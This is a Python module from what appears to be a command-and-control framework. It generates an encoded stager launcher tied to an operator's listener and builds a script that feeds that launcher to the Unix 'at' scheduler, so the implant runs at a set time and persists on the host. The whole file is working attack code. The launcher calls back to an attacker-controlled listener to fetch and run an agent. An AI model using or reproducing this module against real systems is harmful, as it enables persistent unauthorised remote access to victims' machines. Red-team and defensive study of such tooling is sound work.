from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        listener_name = context.params["Listener"]
        time_spec = context.params["Time"]
        user_agent = context.params.get("UserAgent", "default")

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            raise ModuleValidationException(f"[!] Invalid listener: {listener_name}")

        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            encode=True,
            user_agent=user_agent,
        )
        if not launcher or not launcher.strip():
            raise ModuleValidationException("[!] Error in launcher command generation.")

        # Embed the launcher and time as repr'd Python string literals so
        # any embedded quotes, backslashes, or newlines survive verbatim.
        return ModuleResult(
            data=f"""
import subprocess

launcher = {launcher!r}
time_spec = {time_spec!r}

print("[*] Scheduling at job at '" + time_spec + "'")

try:
    proc = subprocess.Popen(
        ["at", time_spec],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    stdout, stderr = proc.communicate(input=launcher.encode())

    if stdout:
        print(stdout.decode().strip())
    if stderr:
        output = stderr.decode().strip()
        if proc.returncode == 0:
            print("[+] " + output)
        else:
            print("[-] " + output)

    if proc.returncode != 0:
        print("[-] 'at' returned non-zero exit code: " + str(proc.returncode))
    else:
        try:
            list_proc = subprocess.Popen(
                ["atq"],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
            )
            list_out, _ = list_proc.communicate()
            if list_out:
                print("[*] Current at queue:")
                print(list_out.decode().strip())
        except FileNotFoundError:
            print("[*] 'atq' not found; cannot list queue.")
        except Exception as e:
            print("[*] Could not list at queue: " + str(e))
except FileNotFoundError:
    print("[-] 'at' command not found. Install the 'at' package (e.g. 'apt install at').")
except Exception as e:
    print("[-] Failed to schedule at job: " + str(e))
"""
        )
